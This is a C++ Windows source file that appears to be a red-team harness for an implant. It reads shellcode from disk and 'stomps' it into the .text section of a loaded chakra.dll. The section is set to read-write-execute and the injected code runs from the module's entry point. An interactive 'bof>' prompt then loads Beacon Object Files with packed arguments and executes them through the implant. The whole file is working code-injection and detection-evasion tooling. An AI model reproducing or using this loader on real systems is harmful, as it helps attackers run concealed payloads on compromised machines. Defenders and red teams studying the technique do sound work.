#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include <implant_args.h>

typedef VOID ( *ScEntry )( _In_ void* );
static ImplantArgs* g_dbg_args   = nullptr;
static char*        g_dbg_output = nullptr;

auto file_read(
    _In_  const char* file_name,
    _Out_ uint32_t&   file_size
) -> uint8_t* {
    HANDLE   file_handle = { nullptr };
    uint8_t* file_buffer = { nullptr };

    if ( (( file_handle = CreateFileA(
        file_name, GENERIC_READ, FILE_SHARE_READ, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr
    ) ) == INVALID_HANDLE_VALUE ) ) {
        printf( "[-] CreateFileA Failed: %lu\n", GetLastError() );
        goto LEAVE;
    }

    if ( ! (( file_size = GetFileSize( file_handle, nullptr ) )) ) {
        printf( "[-] GetFileSize Failed: %lu\n", GetLastError() );
        goto LEAVE;
    }

    file_buffer = static_cast<uint8_t*>( malloc( file_size ) );
    if ( !file_buffer ) {
        printf( "[-] malloc failed: %lu\n", GetLastError() );
        goto LEAVE;
    }

    if ( !ReadFile( file_handle, file_buffer, file_size, nullptr, nullptr ) ) {
        printf( "[-] ReadFile failed: %lu\n", GetLastError() );
        goto LEAVE;
    }

LEAVE:
    if ( file_handle != INVALID_HANDLE_VALUE ) {
        CloseHandle( file_handle );
    }
    return file_buffer;
}

static int parse_int( const char* s ) {
    int v = 0, sign = 1;
    if ( *s == '-' ) { sign = -1; s++; }
    while ( *s >= '0' && *s <= '9' ) { v = v * 10 + ( *s - '0' ); s++; }
    return v * sign;
}

static uint8_t hex_digit( char c ) {
    if ( c >= '0' && c <= '9' ) { return c - '0'; }
    if ( c >= 'a' && c <= 'f' ) { return c - 'a' + 10; }
    if ( c >= 'A' && c <= 'F' ) { return c - 'A' + 10; }
    return 0;
}

// Helper function to dump a buffer as hex
static void print_hex_dump( const uint8_t* data, uint32_t len ) {
    printf( "[*] Packed Args Data (%u bytes): ", len );
    for ( uint32_t i = 0; i < len; i++ ) {
        printf( "%02x ", data[ i ] );
    }
    printf( "\n" );
}

static void pack_int( uint8_t* buf, uint32_t& off, int32_t v ) {
    memcpy( buf + off, &v, 4 ); off += 4;
}
static void pack_short( uint8_t* buf, uint32_t& off, int16_t v ) {
    memcpy( buf + off, &v, 2 ); off += 2;
}
static void pack_str( uint8_t* buf, uint32_t& off, const char* s ) {
    uint32_t len = (uint32_t)strlen( s ) + 1;
    memcpy( buf + off, &len, 4 ); off += 4;
    memcpy( buf + off, s, len );  off += len;
}

// NEW: pack a string whose length is known (still writes the trailing NUL,
//      matching the BeaconDataExtract convention of len = strlen + 1).
static void pack_str_n( uint8_t* buf, uint32_t& off, const char* s, uint32_t len ) {
    uint32_t total = len + 1;
    memcpy( buf + off, &total, 4 ); off += 4;
    if ( len ) {
        memcpy( buf + off, s, len ); off += len;
    }
    buf[ off++ ] = 0;
}
static void pack_bytes_hex( uint8_t* buf, uint32_t& off, const char* hex ) {
    uint32_t hex_len  = (uint32_t)strlen( hex );
    uint32_t byte_len = hex_len / 2;
    memcpy( buf + off, &byte_len, 4 ); off += 4;
    for ( uint32_t i = 0; i < byte_len; i++ ) {
        buf[ off + i ] = ( hex_digit( hex[ i * 2 ] ) << 4 )
                       |   hex_digit( hex[ i * 2 + 1 ] );
    }
    off += byte_len;
}

int main(
    _In_ int    argc,
    _In_ char** argv
) {

    
    if ( argc < 2 ) {
        printf( "[*] %s <shellcode.bin>\n", argv[ 0 ] );
        printf( "    after loading, enter: <bof.o> [arg...]\n" );
        printf( "    arg types: int:N  short:N  str:S  bytes:HEX\n" );
        return 1;
    }

    ScEntry               entry        = { nullptr };
    uint8_t*              sc_buffer    = { nullptr };
    uint32_t              sc_length    = { 0 };
    uintptr_t             image_base   = { 0 };
    PIMAGE_NT_HEADERS     nt_header    = { nullptr };
    PIMAGE_SECTION_HEADER sec_header   = { nullptr };
    PIMAGE_SECTION_HEADER text_section = { nullptr };
    uint32_t              protection   = { 0 };

    //
    // 1. read shellcode
    //
    if ( !(( sc_buffer = file_read( argv[ 1 ], sc_length ) )) ) {
        printf( "[-] failed to read shellcode: %s\n", argv[ 1 ] );
        return 1;
    }
    printf( "[*] shellcode: %u bytes\n", sc_length );

    //
    // 2. stomp shellcode into chakra.dll .text
    //
    if ( ! (( image_base = reinterpret_cast<uintptr_t>(
        LoadLibraryExA( "chakra.dll", nullptr, DONT_RESOLVE_DLL_REFERENCES ) ) )) ) {
        printf( "[-] LoadLibraryExA Failed: %lu\n", GetLastError() );
        free( sc_buffer );
        return 1;
    }

    nt_header  = reinterpret_cast<PIMAGE_NT_HEADERS>(
        image_base + reinterpret_cast<PIMAGE_DOS_HEADER>( image_base )->e_lfanew );
    sec_header = IMAGE_FIRST_SECTION( nt_header );

    for ( int i = 0; i < nt_header->FileHeader.NumberOfSections; i++ ) {
        if ( strcmp( reinterpret_cast<char*>( sec_header[ i ].Name ), ".text" ) == 0 ) {
            text_section = &sec_header[ i ];
            break;
        }
    }
    if ( !text_section ) {
        printf( "[-] .text not found\n" );
        free( sc_buffer );
        return 1;
    }

    uintptr_t text_base = image_base + text_section->VirtualAddress;

    entry = reinterpret_cast<ScEntry>(
        image_base + nt_header->OptionalHeader.AddressOfEntryPoint );

    if ( ! VirtualProtect(
        reinterpret_cast<LPVOID>( text_base ),
        text_section->SizeOfRawData,
        PAGE_READWRITE,
        reinterpret_cast<PDWORD>( &protection ) ) ) {
        printf( "[-] VirtualProtect (RW) Failed: %lu\n", GetLastError() );
        free( sc_buffer );
        return 1;
    }

    memcpy( reinterpret_cast<void*>( entry ), sc_buffer, sc_length );

    //
    // keep whole .text RWX so the stomped shellcode's .rdata (BeaconCtx) is writable
    //
    if ( ! VirtualProtect(
        reinterpret_cast<LPVOID>( text_base ),
        text_section->SizeOfRawData,
        PAGE_EXECUTE_READWRITE,
        reinterpret_cast<PDWORD>( &protection ) ) ) {
        printf( "[-] VirtualProtect (RWX) Failed: %lu\n", GetLastError() );
        free( sc_buffer );
        return 1;
    }

    printf( "[*] shellcode stomped - module loaded, ready for BOFs\n" );

    //
    // 3. interactive BOF execution loop
    //
    const uint32_t args_max = 65536;
    char* output_buf = static_cast<char*>( calloc( 1, 65536 ) );
    if ( !output_buf ) {
        printf( "[-] calloc failed: %lu\n", GetLastError() );
        free( sc_buffer );
        return 1;
    }

    char  line[ 4096 ];
    char* tokens[ 256 ];

    while ( 1 ) {
        printf( "\nbof> " );
        fflush( stdout );

        if ( !fgets( line, sizeof( line ), stdin ) ) {
            break;
        }

        // flush remainder of an overly long line
        if ( !strchr( line, '\n' ) ) {
            int c;
            while ( ( c = getchar() ) != '\n' && c != EOF ) { }
        }

        // tokenize on whitespace, keeping "..." segments intact
        // so that  str:"whoami /all"  stays one token
        int   ntokens = 0;
        char* p       = line;
        while ( *p && ntokens < 256 ) {
            while ( *p == ' ' || *p == '\t' || *p == '\r' || *p == '\n' ) p++;
            if ( !*p ) break;

            tokens[ ntokens++ ] = p;

            bool in_quote = false;
            while ( *p ) {
                if ( *p == '"' ) {
                    in_quote = !in_quote;
                    p++;
                    continue;
                }
                if ( !in_quote &&
                     ( *p == ' ' || *p == '\t' || *p == '\r' || *p == '\n' ) ) {
                    break;
                }
                p++;
            }
            if ( *p ) *p++ = 0;
        }

        if ( ntokens == 0 ) continue;
        if ( strcmp( tokens[ 0 ], "exit" ) == 0 ||
             strcmp( tokens[ 0 ], "quit" ) == 0 ) break;

        const char* bof_path = tokens[ 0 ];

        //
        // pack BOF args
        //
        uint8_t* args_data = static_cast<uint8_t*>( calloc( 1, args_max ) );
        if ( !args_data ) {
            printf( "[-] calloc failed: %lu\n", GetLastError() );
            continue;
        }
        uint32_t args_size = 0;

        bool arg_error = false;
        for ( int i = 1; i < ntokens; i++ ) {
            const char* arg = tokens[ i ];

            if ( strncmp( arg, "int:", 4 ) == 0 ) {
                pack_int( args_data, args_size, parse_int( arg + 4 ) );
            }
            else if ( strncmp( arg, "short:", 6 ) == 0 ) {
                pack_short( args_data, args_size, (int16_t)parse_int( arg + 6 ) );
            }
            else if ( strncmp( arg, "str:", 4 ) == 0 ) {
                const char* val  = arg + 4;
                uint32_t    vlen = (uint32_t)strlen( val );

                // strip one surrounding pair of double quotes
                //   str:"whoami /all"  ->  whoami /all
                //   str:whoami         ->  whoami
                if ( vlen >= 2 && val[ 0 ] == '"' && val[ vlen - 1 ] == '"' ) {
                    pack_str_n( args_data, args_size, val + 1, vlen - 2 );
                }
                else {
                    pack_str( args_data, args_size, val );
                }
            }
            else if ( strncmp( arg, "bytes:", 6 ) == 0 ) {
                pack_bytes_hex( args_data, args_size, arg + 6 );
            }
            else {
                printf( "[-] unknown arg type: %s\n", arg );
                arg_error = true;
                break;
            }

            if ( args_size > args_max - 8 ) {
                printf( "[-] args buffer overflow\n" );
                arg_error = true;
                break;
            }
        }
        if ( arg_error ) { free( args_data ); continue; }

        // --- DEBUG: Print packed arguments ---
        printf( "[*] Packing complete. Total args size: %u bytes\n", args_size );
        print_hex_dump( args_data, args_size );

        //
        // read BOF
        //
        uint32_t bof_length = 0;
        uint8_t* bof_buffer = file_read( bof_path, bof_length );
        if ( !bof_buffer ) {
            printf( "[-] failed to read BOF: %s\n", bof_path );
            free( args_data );
            continue;
        }

        printf( "[*] BOF: %s (%u bytes), args: %u bytes\n",
                bof_path, bof_length, args_size );

        //
        // execute BOF
        //
        ImplantArgs args = { 0 };
        args.bof_data      = bof_buffer;
        args.bof_size      = bof_length;
        args.bof_args_data = args_data;
        args.bof_args_size = args_size;
        args.output_max    = 65536;
        args.output        = output_buf;
        args.output_len    = 0;
        args.exit_code     = 0;

        memset( output_buf, 0, 65536 );

        entry( &args );

        printf( "[*] exit_code = %u, output_len = %u\n",
                args.exit_code, args.output_len );

        if ( args.output_len > 0 ) {
            fwrite( args.output, 1, args.output_len, stdout );
        }

        free( bof_buffer );
        free( args_data );
    }

    free( output_buf );
    free( sc_buffer );
    return 0;
}
